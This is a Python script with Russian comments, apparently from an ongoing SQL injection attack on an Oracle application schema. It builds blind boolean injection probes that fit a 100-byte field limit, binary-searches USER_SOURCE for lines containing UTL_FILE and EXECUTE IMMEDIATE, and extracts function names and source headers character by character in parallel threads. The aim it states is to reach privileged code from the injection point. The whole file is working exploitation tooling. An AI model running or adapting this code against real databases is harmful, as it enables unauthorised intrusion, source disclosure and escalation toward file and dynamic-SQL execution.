"""Где в исходниках прикладной схемы лежит привилегированный код (F-14).

Установлено (exec_ident7): маркеры UTL_FILE и EXECUTE IMMEDIATE встречаются
в строках USER_SOURCE с TYPE='FUNCTION' — то есть в коде функций прикладной
схемы. Функция прикладной схемы вызывается прямо из выражения SELECT, то
есть из точки инъекции.

Почему не «SELECT MIN(NAME) ... WHERE INSTR(TEXT,'UTL_FILE')»:
выражение с MIN(NAME) не помещается в лимит поля (100 B) вместе с
пробой символа, и проба молча не выполняется — все позиции читаются как
«?». Рабочая форма адреса, уже применённая в src_row.py:

    (SELECT NAME FROM USER_SOURCE WHERE LINE=<n> AND INSTR(TEXT,'<токен>')!=0)

Поэтому сначала дешёвыми пробами находится номер строки с маркером —
разбиением диапазона LINE пополам, — а потом по паре (LINE, токен)
читаются имя объекта и его заголовок: там сигнатура функции.

    python3 app_src_find.py lines            # номера строк с маркерами
    python3 app_src_find.py name <line> <токен>
    python3 app_src_find.py head <имя>       # строки 1–3 объекта
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import src_row                      # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'app_src_find.json')

MARKERS = ['UTL_FILE', 'EXECUTE IMM']
MAX_LINE = 1400


def log(msg):
    print(msg, flush=True)


def store(state):
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)


def probe(cond):
    """Истина/ложь по условию; False — проба не поместилась или не выполнилась."""
    payload = src_row.payload(cond)
    if len(payload) > src_row.LIMIT:
        log('  не помещается (%d B): %s' % (len(payload), cond[:70]))
        return False
    try:
        return src_row.truth(cond)
    except Exception as exc:  # noqa: BLE001
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:60]))
        return False


def range_has(marker, lo, hi):
    """Есть ли строка с маркером в диапазоне LINE."""
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE INSTR(TEXT,'%s')!=0"
            " AND LINE BETWEEN %d AND %d)" % (marker, lo, hi))
    return probe(cond)


def find_lines(marker, max_line=MAX_LINE):
    """Номера строк с маркером: диапазон делится пополам, пока не останется
    одна строка или диапазон перестанет содержать маркер."""
    found = []

    def split(lo, hi):
        if lo > hi:
            return
        if not range_has(marker, lo, hi):
            return
        if lo == hi:
            found.append(lo)
            return
        mid = (lo + hi) // 2
        split(lo, mid)
        split(mid + 1, hi)

    split(1, max_line)
    return sorted(found)


def read_line(field, line, token, maxpos=160):
    inner = ("(SELECT %s FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)"
             % (field, line, token))
    text, stats = src_row.read_positions(inner, maxpos=maxpos, workers=24)
    log('  %s (строка %d): %r (%d проб, %d ошибок)'
        % (field, line, text, stats['probes'], stats['errors']))
    return text, stats


def main():
    state = {}
    if os.path.exists(OUT):
        try:
            with open(OUT, encoding='utf-8') as fh:
                state = json.load(fh)
        except ValueError:
            state = {}
    state.setdefault('markers', {})
    state['generatedAt'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())

    mode = sys.argv[1] if len(sys.argv) > 1 else 'lines'

    if mode == 'lines':
        for marker in MARKERS:
            lines = find_lines(marker)
            state['markers'][marker] = {'lines': lines}
            log('%s → строки %s' % (marker, lines))
            store(state)

    elif mode == 'name':
        marker = sys.argv[2]
        line = int(sys.argv[3])
        token = sys.argv[4] if len(sys.argv) > 4 else marker
        name, _stats = read_line('NAME', line, token, maxpos=40)
        state['markers'].setdefault(marker, {})['name:%d' % line] = name
        store(state)

    elif mode == 'head':
        name = sys.argv[2]
        for line in (1, 2, 3):
            inner = ("(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)"
                     % (name, line))
            text, _stats = src_row.read_positions(inner, maxpos=200, workers=24)
            log('  %s:%d → %r' % (name, line, text))
            state.setdefault('heads', {})['%s:%d' % (name, line)] = text
            store(state)

    store(state)
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
